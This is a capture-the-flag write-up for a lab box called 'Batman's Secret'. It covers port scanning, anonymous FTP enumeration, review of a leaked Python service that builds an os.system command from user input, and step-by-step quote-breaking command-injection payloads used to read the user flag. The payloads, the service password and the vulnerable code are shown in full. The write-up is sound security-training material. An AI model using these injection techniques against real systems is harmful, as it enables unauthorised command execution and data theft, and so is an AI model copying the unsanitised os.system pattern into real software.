# Batman's Secret — User Flag

**Category:** Injection
**Target:** `10.10.0.31`

## Techniques used

- Network enumeration / port scanning
- Anonymous FTP enumeration
- Source code review (white-box analysis of a leaked script)
- OS command injection (shell metacharacter / quote-breaking injection)

## Tools used

- `nmap` — port/service discovery
- `ftp` — anonymous FTP client
- `nc` (ncat) — raw TCP interaction with the custom service
- `cat` — local file inspection

## Methodology

### 1. Reconnaissance

A full TCP port scan with service/version detection was run against the target:

```
nmap -sV -sC -p- 10.10.0.31
```

**Output (relevant excerpt):**

```
PORT     STATE SERVICE VERSION
21/tcp   open  ftp     vsftpd 3.0.5
| ftp-anon: Anonymous FTP login allowed (FTP code 230)
| -rwxr-xr-x    1 0        0            1115 Jul 23 13:42 alert.py
|_drwxrwxrwx    1 0        0            4096 Jul 23 13:42 logs [NSE: writeable]
22/tcp   open  ssh     OpenSSH 10.0p2 Debian 7+deb13u4 (protocol 2.0)
3000/tcp open  ppp?
| fingerprint-strings:
|   Gotham Hotline: Identify yourself.
|   $> Unauthorized signal. Transmission terminated.
```

Three services were identified:
- **FTP (21)** — anonymous login allowed, with a writeable `logs/` directory and a readable `alert.py` script.
- **SSH (22)** — standard OpenSSH, no credentials available, not pursued.
- **Custom TCP service (3000)** — a "Gotham Hotline" prompt expecting an authentication string.

### 2. Anonymous FTP enumeration

Connected to the FTP service using the `anonymous` account:

```
ftp 10.10.0.31
Name (10.10.0.31:root): anonymous
Password: anonymous@test.com
230 Login successful.
```

Listed and downloaded the exposed files:

```
ftp> ls
-rwxr-xr-x    1 0        0            1115 Jul 23 13:42 alert.py
drwxrwxrwx    1 0        0            4096 Jul 23 13:42 logs
ftp> get alert.py
ftp> cd logs
ftp> get report.txt
```

### 3. Source code review

`alert.py` is the script behind the port 3000 service:

```python
import os
import socket
import time

HOST = "0.0.0.0"
PORT = 3000

def handle_client(conn, addr):
    conn.send("Gotham Hotline: Identify yourself.\n$> ".encode("utf-8"))
    data = conn.recv(1024).strip().decode()

    if data == "G0th4mN33dsTh3B4t!":
        conn.send(b'Authorized signal. What is the emergency?\n$> ')
        alert_text = conn.recv(1024).strip().decode()
        os.system("bash -c 'echo %s > /opt/hotline/logs/report.txt'" % alert_text)
        conn.send(b"Alert received. Mobilizing Knightfall Protocol.\n")
        ...
```

**Vulnerability identified:** the user-controlled `alert_text` value is concatenated, unsanitized, into a shell command executed via `os.system`. This is a classic **OS command injection**. The value is injected inside `bash -c '...'`, so the injection must first break out of the single-quoted context.

### 4. Exploitation — breaking out of the quoted context

The constructed command is:

```
bash -c 'echo <alert_text> > /opt/hotline/logs/report.txt'
```

To inject an arbitrary command, the payload must:
1. Close the single quote opened by the script (`'`).
2. Insert a command separator (`|` or `;`).
3. Insert the arbitrary command.
4. Comment out (`#`) the remainder of the original line (the trailing `> /opt/hotline/logs/report.txt'`), so the leftover unmatched quote does not cause a syntax error.

Several iterations were needed to reach a working payload (documented failures below, for methodology transparency):

| Attempt | Payload | Result |
|---|---|---|
| 1 | `'tree'` | No effect — quotes re-open/close with no injected content, treated as literal text |
| 2 | `' \|tree\| '` | Still fully quoted — pipe characters treated as literal text |
| 3 | `'\| whoami > /opt/hotline/logs/report.txt#` | Failed — `#` glued to `.txt` is not recognized as a comment (needs a preceding space), leaving an unterminated quote → shell syntax error, empty file |
| 4 (working) | `'\| whoami > /opt/hotline/logs/report.txt #` | **Success** — space before `#` makes it a real comment, closing the dangling quote issue |

Connection to the service and exploitation (interactive, to guarantee the two `recv()` calls of the server receive password and payload as separate reads):

```
nc -v 10.10.0.31 3000
Ncat: Connected to 10.10.0.31:3000.
Gotham Hotline: Identify yourself.
$> G0th4mN33dsTh3B4t!
Authorized signal. What is the emergency?
$> '| whoami > /opt/hotline/logs/report.txt #
Alert received. Mobilizing Knightfall Protocol.
Batmobile deployed.
```

Note: the server always replies with "Alert received..." regardless of whether the injected shell command actually succeeded (`os.system`'s return value is never checked), so the confirmation message cannot be used to validate success — the resulting file must be checked directly.

Verification via FTP:

```
ftp 10.10.0.31
cd logs
get report.txt
bye
cat report.txt
```

**Output:** `bruce`

This confirms command execution as the system user **`bruce`**, and remote command injection is achieved.

### 5. Locating and reading the flag

Enumerated the home directory of the identified user:

```
'| ls -la /home/bruce > /opt/hotline/logs/report.txt #
```

**Output:**

```
drwx------ 1 bruce bruce 4096 Aug 27 09:32 .
drwxr-xr-x 1 root  root  4096 Aug 27 09:32 ..
-rw-r--r-- 1 bruce bruce  220 May  9 11:07 .bash_logout
-rw-r--r-- 1 bruce bruce 3526 May  9 11:07 .bashrc
-rw-r--r-- 1 bruce bruce  807 May  9 11:07 .profile
-r-------- 1 bruce bruce   28 Jul 23 13:42 user.txt
```

`user.txt` is owned by `bruce` and readable only by its owner — exactly the identity our injected commands run as.

Final payload to read the flag:

```
'| cat /home/bruce/user.txt > /opt/hotline/logs/report.txt #
```

Retrieved via FTP (`get report.txt`) → **flag captured**.

## Root cause

Unsanitized user input concatenated directly into a shell command string passed to `os.system()`, combined with a single-quoted shell context that can be escaped with a crafted payload.

## Evidence / artifacts

- `alert.py` — downloaded via anonymous FTP (source of the vulnerability).
- `report.txt` — reused as the exfiltration channel for command output throughout the exploitation.
